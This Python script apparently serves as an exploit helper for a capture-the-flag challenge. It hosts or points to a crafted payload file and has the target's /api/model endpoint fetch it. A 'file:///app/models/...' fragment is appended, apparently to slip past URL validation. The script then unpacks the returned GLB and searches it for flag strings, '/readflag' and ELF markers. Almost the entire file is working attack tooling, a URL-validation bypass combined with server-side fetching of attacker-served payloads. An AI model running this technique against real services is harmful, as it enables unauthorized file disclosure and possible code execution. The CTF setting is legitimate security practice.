#!/usr/bin/env python3
"""One-command /api/model payload roundtrip helper.

Works in two modes:
  1) Supply --payload-url for a URL already reachable by the challenge server.
  2) Supply --serve-payload and --public-payload-url to serve a local file and tell
     the challenge where to fetch it.  For a local Docker test this is often a host
     bridge URL such as http://172.17.0.1:8800/payload.fbx; for a remote instance it
     must be a genuinely public URL.

The helper appends the validation fragment '#file:///app/models/pm0001_00.glb',
saves the raw response, extracts GLB chunks/images/bufferViews, and greps extracted
bytes for useful markers.
"""
from __future__ import annotations
import argparse, base64, contextlib, functools, http.server, json, mimetypes, os, socketserver, struct, sys, threading, time, urllib.parse, urllib.request
from pathlib import Path

MARKERS = [b'SEKAI{', b'readFlag', b'/readflag', b'FBX2glTF', b'ELF', b'package.json']

class QuietHandler(http.server.SimpleHTTPRequestHandler):
    def log_message(self, fmt: str, *args: object) -> None:
        sys.stderr.write('[http] ' + fmt % args + '\n')

def start_server(root: Path, bind: str, port: int):
    handler = functools.partial(QuietHandler, directory=str(root))
    httpd = socketserver.TCPServer((bind, port), handler)
    th = threading.Thread(target=httpd.serve_forever, daemon=True)
    th.start()
    return httpd

def parse_glb(raw: bytes, outdir: Path) -> dict | None:
    (outdir / 'model.glb').write_bytes(raw)
    if raw[:4] != b'glTF' or len(raw) < 20:
        (outdir / 'not_glb.bin').write_bytes(raw)
        return None
    off = 12
    j = None
    bin_chunk = b''
    while off + 8 <= len(raw):
        ln, typ = struct.unpack_from('<II', raw, off); off += 8
        chunk = raw[off:off+ln]; off += ln
        if typ == 0x4e4f534a:
            j = json.loads(chunk.rstrip(b' \t\r\n\0'))
        elif typ == 0x004e4942:
            bin_chunk = chunk
    if j is None:
        return None
    (outdir / 'model.json').write_text(json.dumps(j, indent=2))
    (outdir / 'model.bin').write_bytes(bin_chunk)
    for i, bv in enumerate(j.get('bufferViews', [])):
        if bv.get('buffer', 0) != 0:
            continue
        s = bv.get('byteOffset', 0); e = s + bv.get('byteLength', 0)
        dat = bin_chunk[s:e]
        (outdir / f'bufferView_{i:04d}_{len(dat)}.bin').write_bytes(dat)
    for i, img in enumerate(j.get('images', [])):
        if 'bufferView' not in img:
            continue
        bv = j['bufferViews'][img['bufferView']]
        s = bv.get('byteOffset', 0); dat = bin_chunk[s:s+bv.get('byteLength', 0)]
        mime = img.get('mimeType', 'application/octet-stream')
        ext = mimetypes.guess_extension(mime) or '.bin'
        safe = ''.join(c if c.isalnum() or c in '._-' else '_' for c in img.get('name', f'image{i}'))[:80]
        (outdir / f'image_{i:02d}_{safe}{ext}').write_bytes(dat)
    return j

def extract_response(body: bytes, outdir: Path) -> bytes:
    outdir.mkdir(parents=True, exist_ok=True)
    (outdir / 'response.raw').write_bytes(body)
    raw = body
    try:
        js = json.loads(body)
        (outdir / 'response.json').write_text(json.dumps(js, indent=2))
        if isinstance(js, dict) and 'glb' in js:
            raw = base64.b64decode(js['glb'])
    except Exception:
        pass
    parse_glb(raw, outdir)
    return raw

def grep_markers(outdir: Path) -> list[str]:
    hits = []
    for p in sorted(outdir.rglob('*')):
        if not p.is_file() or p.stat().st_size > 50_000_000:
            continue
        data = p.read_bytes()
        for m in MARKERS:
            idx = data.find(m)
            if idx != -1:
                ctx = data[max(0, idx-40):idx+120]
                hits.append(f'{p.relative_to(outdir)}: marker {m!r} at {idx}; context={ctx!r}')
    return hits

def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument('base_url', help='challenge origin, e.g. http://127.0.0.1:3124 or https://instance')
    src = ap.add_mutually_exclusive_group(required=True)
    src.add_argument('--payload-url', help='URL reachable by the challenge server')
    src.add_argument('--serve-payload', type=Path, help='payload file to serve from a local HTTP server')
    ap.add_argument('--public-payload-url', help='URL the challenge should use for --serve-payload, e.g. http://172.17.0.1:8800/payload.fbx')
    ap.add_argument('--bind', default='0.0.0.0')
    ap.add_argument('--port', type=int, default=8800)
    ap.add_argument('--suffix', default='file:///app/models/pm0001_00.glb')
    ap.add_argument('--outdir', type=Path, default=Path('api_roundtrip_out'))
    args = ap.parse_args()

    httpd = None
    if args.serve_payload:
        if not args.public_payload_url:
            raise SystemExit('--public-payload-url is required with --serve-payload')
        root = args.serve_payload.resolve().parent
        httpd = start_server(root, args.bind, args.port)
        payload_url = args.public_payload_url
        time.sleep(0.2)
    else:
        payload_url = args.payload_url
    if '#' not in payload_url:
        payload_url += '#' + args.suffix
    url = args.base_url.rstrip('/') + '/api/model?' + urllib.parse.urlencode({'filename': payload_url})
    print('request', url)
    try:
        with urllib.request.urlopen(urllib.request.Request(url, headers={'User-Agent':'attempt-gpt-20-roundtrip/1.0'}), timeout=90) as r:
            body = r.read(); status = r.status; ctype = r.headers.get('content-type','')
    except urllib.error.HTTPError as e:
        body = e.read(); status = e.code; ctype = e.headers.get('content-type','')
    print('status', status, 'content-type', ctype, 'bytes', len(body))
    raw = extract_response(body, args.outdir)
    print('decoded/raw model bytes', len(raw), 'head', raw[:16].hex())
    hits = grep_markers(args.outdir)
    if hits:
        print('MARKER HITS:')
        for h in hits:
            print(' ', h)
    else:
        print('no marker hits')
    if httpd:
        httpd.shutdown()

if __name__ == '__main__':
    main()
